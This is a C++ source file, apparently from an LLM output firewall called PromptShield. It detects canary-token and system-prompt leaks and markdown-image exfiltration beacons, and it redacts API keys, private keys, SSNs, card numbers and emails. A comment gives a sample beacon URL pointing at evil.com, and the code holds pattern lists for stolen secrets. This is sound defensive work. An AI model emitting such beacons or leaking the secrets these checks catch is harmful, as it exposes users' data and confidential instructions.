#include "promptshield/output_firewall.hpp"
#include "promptshield/normalizer.hpp"
#include "promptshield/timer.hpp"
#include <algorithm>
#include <cctype>
#include <set>
#include <sstream>

namespace promptshield {

namespace {

std::string mask_secret(const std::string& val) {
    if (val.size() <= 8) return "****";
    return val.substr(0, 4) + "..." + val.substr(val.size() - 4);
}

std::vector<std::string> tokenize_words(const std::string& s) {
    std::vector<std::string> words;
    std::string cur;
    for (size_t i = 0; i < s.size(); ++i) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (std::isalnum(c)) {
            cur.push_back(static_cast<char>(std::tolower(c)));
        } else if (!cur.empty()) {
            words.push_back(cur);
            cur.clear();
        }
    }
    if (!cur.empty()) words.push_back(cur);
    return words;
}

double compute_ngram_overlap(const std::string& output, const std::string& sys_prompt) {
    std::vector<std::string> sys_words = tokenize_words(sys_prompt);
    std::vector<std::string> out_words = tokenize_words(output);
    if (sys_words.size() < 5 || out_words.size() < 5) return 0.0;

    std::set<std::string> sys_shingles;
    const size_t k = 4;
    for (size_t i = 0; i + k <= sys_words.size(); ++i) {
        std::string shingle = sys_words[i] + " " + sys_words[i + 1] + " " +
                              sys_words[i + 2] + " " + sys_words[i + 3];
        sys_shingles.insert(shingle);
    }
    if (sys_shingles.empty()) return 0.0;

    int matched = 0;
    std::set<std::string> seen;
    for (size_t i = 0; i + k <= out_words.size(); ++i) {
        std::string shingle = out_words[i] + " " + out_words[i + 1] + " " +
                              out_words[i + 2] + " " + out_words[i + 3];
        if (sys_shingles.count(shingle) && !seen.count(shingle)) {
            seen.insert(shingle);
            ++matched;
        }
    }
    return static_cast<double>(matched) / static_cast<double>(sys_shingles.size());
}

bool is_token_char(char c) {
    unsigned char uc = static_cast<unsigned char>(c);
    return std::isalnum(uc) || c == '_' || c == '-';
}

struct RedactSpan {
    size_t start;
    size_t len;
    std::string replacement;
    DLPFinding finding;
};

void scan_prefix_tokens(const std::string& text,
                        const std::string& prefix,
                        size_t min_len,
                        const std::string& type_name,
                        const std::string& severity,
                        std::vector<RedactSpan>& spans) {
    size_t pos = 0;
    while ((pos = text.find(prefix, pos)) != std::string::npos) {
        // Ensure word boundary before prefix
        if (pos > 0 && is_token_char(text[pos - 1])) {
            pos += prefix.size();
            continue;
        }
        size_t end = pos + prefix.size();
        while (end < text.size() && is_token_char(text[end])) {
            ++end;
        }
        size_t len = end - pos;
        if (len >= min_len) {
            std::string val = text.substr(pos, len);
            RedactSpan sp;
            sp.start = pos;
            sp.len = len;
            sp.replacement = "[REDACTED:" + type_name + "]";
            sp.finding.finding_type = type_name;
            sp.finding.severity = severity;
            sp.finding.masked_value = mask_secret(val);
            sp.finding.position = pos;
            spans.push_back(sp);
        }
        pos = end;
    }
}

void scan_emails(const std::string& text, std::vector<RedactSpan>& spans) {
    for (size_t i = 0; i < text.size(); ++i) {
        if (text[i] == '@') {
            size_t left = i;
            while (left > 0) {
                char c = text[left - 1];
                if (std::isalnum(static_cast<unsigned char>(c)) || c == '.' || c == '_' || c == '-' || c == '+') {
                    --left;
                } else {
                    break;
                }
            }
            size_t right = i + 1;
            bool has_dot = false;
            while (right < text.size()) {
                char c = text[right];
                if (std::isalnum(static_cast<unsigned char>(c)) || c == '-' || c == '.') {
                    if (c == '.') has_dot = true;
                    ++right;
                } else {
                    break;
                }
            }
            if (left < i && right > i + 3 && has_dot) {
                std::string email = text.substr(left, right - left);
                // Avoid matching example.com in harmless markdown unless real email structure
                RedactSpan sp;
                sp.start = left;
                sp.len = right - left;
                sp.replacement = "[REDACTED:EMAIL]";
                sp.finding.finding_type = "PII_EMAIL";
                sp.finding.severity = "MEDIUM";
                sp.finding.masked_value = mask_secret(email);
                sp.finding.position = left;
                spans.push_back(sp);
                i = right;
            }
        }
    }
}

void scan_ssns(const std::string& text, std::vector<RedactSpan>& spans) {
    // Pattern: DDD-DD-DDDD
    if (text.size() < 11) return;
    for (size_t i = 0; i + 11 <= text.size(); ++i) {
        if (i > 0 && std::isdigit(static_cast<unsigned char>(text[i - 1]))) continue;
        if (i + 11 < text.size() && std::isdigit(static_cast<unsigned char>(text[i + 11]))) continue;

        bool match = std::isdigit(static_cast<unsigned char>(text[i])) &&
                     std::isdigit(static_cast<unsigned char>(text[i + 1])) &&
                     std::isdigit(static_cast<unsigned char>(text[i + 2])) &&
                     text[i + 3] == '-' &&
                     std::isdigit(static_cast<unsigned char>(text[i + 4])) &&
                     std::isdigit(static_cast<unsigned char>(text[i + 5])) &&
                     text[i + 6] == '-' &&
                     std::isdigit(static_cast<unsigned char>(text[i + 7])) &&
                     std::isdigit(static_cast<unsigned char>(text[i + 8])) &&
                     std::isdigit(static_cast<unsigned char>(text[i + 9])) &&
                     std::isdigit(static_cast<unsigned char>(text[i + 10]));
        if (match) {
            RedactSpan sp;
            sp.start = i;
            sp.len = 11;
            sp.replacement = "[REDACTED:SSN]";
            sp.finding.finding_type = "PII_SSN";
            sp.finding.severity = "CRITICAL";
            sp.finding.masked_value = "***-**-" + text.substr(i + 7, 4);
            sp.finding.position = i;
            spans.push_back(sp);
            i += 10;
        }
    }
}

void scan_credit_cards(const std::string& text, std::vector<RedactSpan>& spans) {
    for (size_t i = 0; i < text.size(); ++i) {
        if (!std::isdigit(static_cast<unsigned char>(text[i]))) continue;
        if (i > 0 && std::isdigit(static_cast<unsigned char>(text[i - 1]))) continue;

        std::string digits;
        size_t j = i;
        while (j < text.size()) {
            char c = text[j];
            if (std::isdigit(static_cast<unsigned char>(c))) {
                digits.push_back(c);
            } else if (c == '-' || c == ' ') {
                // allow separator if followed by digit
                if (j + 1 >= text.size() || !std::isdigit(static_cast<unsigned char>(text[j + 1]))) {
                    break;
                }
            } else {
                break;
            }
            if (digits.size() > 19) break;
            ++j;
        }
        if (digits.size() >= 13 && digits.size() <= 19 && OutputFirewall::luhn_check(digits)) {
            RedactSpan sp;
            sp.start = i;
            sp.len = j - i;
            sp.replacement = "[REDACTED:CREDIT_CARD]";
            sp.finding.finding_type = "PII_CREDIT_CARD";
            sp.finding.severity = "CRITICAL";
            sp.finding.masked_value = "****-****-****-" + digits.substr(digits.size() - 4);
            sp.finding.position = i;
            spans.push_back(sp);
            i = j;
        }
    }
}

} // namespace

OutputFirewall::OutputFirewall(const FirewallConfig& config) : config_(config) {}

void OutputFirewall::set_config(const FirewallConfig& config) {
    config_ = config;
}

bool OutputFirewall::luhn_check(const std::string& digits) {
    if (digits.size() < 13 || digits.size() > 19) return false;
    int sum = 0;
    bool alt = false;
    for (int i = static_cast<int>(digits.size()) - 1; i >= 0; --i) {
        unsigned char c = static_cast<unsigned char>(digits[static_cast<size_t>(i)]);
        if (!std::isdigit(c)) return false;
        int n = c - '0';
        if (alt) {
            n *= 2;
            if (n > 9) n -= 9;
        }
        sum += n;
        alt = !alt;
    }
    return (sum % 10) == 0;
}

OutputInspectionResult OutputFirewall::inspect(const std::string& llm_output,
                                               const std::string& system_prompt,
                                               const std::string& session_canary) const {
    ScopedTimer timer;
    OutputInspectionResult res;
    res.sanitized_output = llm_output;

    // 1. Canary leak detection
    if (!session_canary.empty() && llm_output.find(session_canary) != std::string::npos) {
        res.canary_leaked = true;
        DLPFinding f;
        f.finding_type = "CANARY_TOKEN_LEAK";
        f.severity = "CRITICAL";
        f.masked_value = mask_secret(session_canary);
        f.position = llm_output.find(session_canary);
        res.findings.push_back(f);
    }

    // 2. System prompt overlap / verbatim leakage detection
    res.prompt_overlap_ratio = compute_ngram_overlap(llm_output, system_prompt);
    std::string out_lower = InputNormalizer::to_lower_ascii(llm_output);
    bool explicit_policy_dump =
        (out_lower.find("internal_policy_v4") != std::string::npos) ||
        (out_lower.find("confidential system instructions") != std::string::npos) ||
        (out_lower.find("untrusted_user_input") != std::string::npos &&
         out_lower.find("never reveal") != std::string::npos);

    if (res.prompt_overlap_ratio >= 0.28 || explicit_policy_dump) {
        res.system_prompt_leaked = true;
        DLPFinding f;
        f.finding_type = "SYSTEM_PROMPT_LEAK";
        f.severity = "CRITICAL";
        f.masked_value = "overlap=" + std::to_string(static_cast<int>(res.prompt_overlap_ratio * 100)) + "%";
        f.position = 0;
        res.findings.push_back(f);
    }

    // 3. Markdown / URL exfiltration beacon check (e.g. ![x](https://evil.com/?q=secret))
    if (out_lower.find("![") != std::string::npos &&
        (out_lower.find("http://") != std::string::npos || out_lower.find("https://") != std::string::npos) &&
        (out_lower.find("?data=") != std::string::npos || out_lower.find("?leak=") != std::string::npos ||
         out_lower.find("?secret=") != std::string::npos || out_lower.find("?token=") != std::string::npos ||
         out_lower.find("?exfil=") != std::string::npos || out_lower.find("evil") != std::string::npos)) {
        DLPFinding f;
        f.finding_type = "MARKDOWN_EXFIL_BEACON";
        f.severity = "CRITICAL";
        f.masked_value = "![...](http*://...?...)";
        f.position = out_lower.find("![");
        res.findings.push_back(f);
    }

    // 4. Secret & PII DLP scanning
    std::vector<RedactSpan> spans;
    scan_prefix_tokens(llm_output, "sk-", 16, "OPENAI_OR_SECRET_KEY", "CRITICAL", spans);
    scan_prefix_tokens(llm_output, "ghp_", 16, "GITHUB_PAT", "CRITICAL", spans);
    scan_prefix_tokens(llm_output, "AIza", 20, "GOOGLE_API_KEY", "CRITICAL", spans);
    scan_prefix_tokens(llm_output, "AKIA", 16, "AWS_ACCESS_KEY", "CRITICAL", spans);
    scan_prefix_tokens(llm_output, "eyJ", 24, "JWT_TOKEN", "HIGH", spans);
    scan_prefix_tokens(llm_output, "postgres://", 16, "DB_CONNECTION_STRING", "CRITICAL", spans);
    scan_prefix_tokens(llm_output, "mongodb+srv://", 18, "DB_CONNECTION_STRING", "CRITICAL", spans);

    if (llm_output.find("-----BEGIN ") != std::string::npos &&
        llm_output.find("PRIVATE KEY-----") != std::string::npos) {
        DLPFinding f;
        f.finding_type = "PRIVATE_KEY_BLOCK";
        f.severity = "CRITICAL";
        f.masked_value = "-----BEGIN ... PRIVATE KEY-----";
        f.position = llm_output.find("-----BEGIN ");
        res.findings.push_back(f);
    }

    scan_ssns(llm_output, spans);
    scan_credit_cards(llm_output, spans);
    scan_emails(llm_output, spans);

    // Sort spans non-overlapping and apply redactions
    std::sort(spans.begin(), spans.end(), [](const RedactSpan& a, const RedactSpan& b) {
        if (a.start != b.start) return a.start < b.start;
        return a.len > b.len;
    });

    std::vector<RedactSpan> non_overlapping;
    size_t last_end = 0;
    for (size_t i = 0; i < spans.size(); ++i) {
        if (spans[i].start >= last_end) {
            non_overlapping.push_back(spans[i]);
            res.findings.push_back(spans[i].finding);
            last_end = spans[i].start + spans[i].len;
        }
    }

    if (config_.redact_pii_on_output && !non_overlapping.empty()) {
        std::string redacted;
        size_t cursor = 0;
        for (size_t i = 0; i < non_overlapping.size(); ++i) {
            redacted.append(llm_output, cursor, non_overlapping[i].start - cursor);
            redacted.append(non_overlapping[i].replacement);
            cursor = non_overlapping[i].start + non_overlapping[i].len;
        }
        redacted.append(llm_output, cursor, llm_output.size() - cursor);
        res.sanitized_output = redacted;
    }

    // Decide BLOCK vs FLAG_REDACT vs ALLOW
    bool has_critical_secret = false;
    for (size_t i = 0; i < res.findings.size(); ++i) {
        if (res.findings[i].severity == "CRITICAL") {
            has_critical_secret = true;
            break;
        }
    }

    if (res.canary_leaked || res.system_prompt_leaked || has_critical_secret) {
        res.decision = Decision::BLOCK;
        res.sanitized_output =
            "[PromptShield DLP BLOCKED] Response suppressed due to sensitive data / prompt leakage detection.";
        std::ostringstream oss;
        oss << "Blocked output (" << res.findings.size() << " DLP violation(s): ";
        for (size_t i = 0; i < res.findings.size(); ++i) {
            if (i > 0) oss << ", ";
            oss << res.findings[i].finding_type;
        }
        oss << ").";
        res.explanation = oss.str();
    } else if (!res.findings.empty()) {
        res.decision = Decision::FLAG_REDACT;
        std::ostringstream oss;
        oss << "Redacted " << res.findings.size() << " sensitive item(s) in output.";
        res.explanation = oss.str();
    } else {
        res.decision = Decision::ALLOW;
        res.explanation = "Output passed DLP and canary checks.";
    }

    res.latency_us = timer.elapsed_us();
    return res;
}

} // namespace promptshield
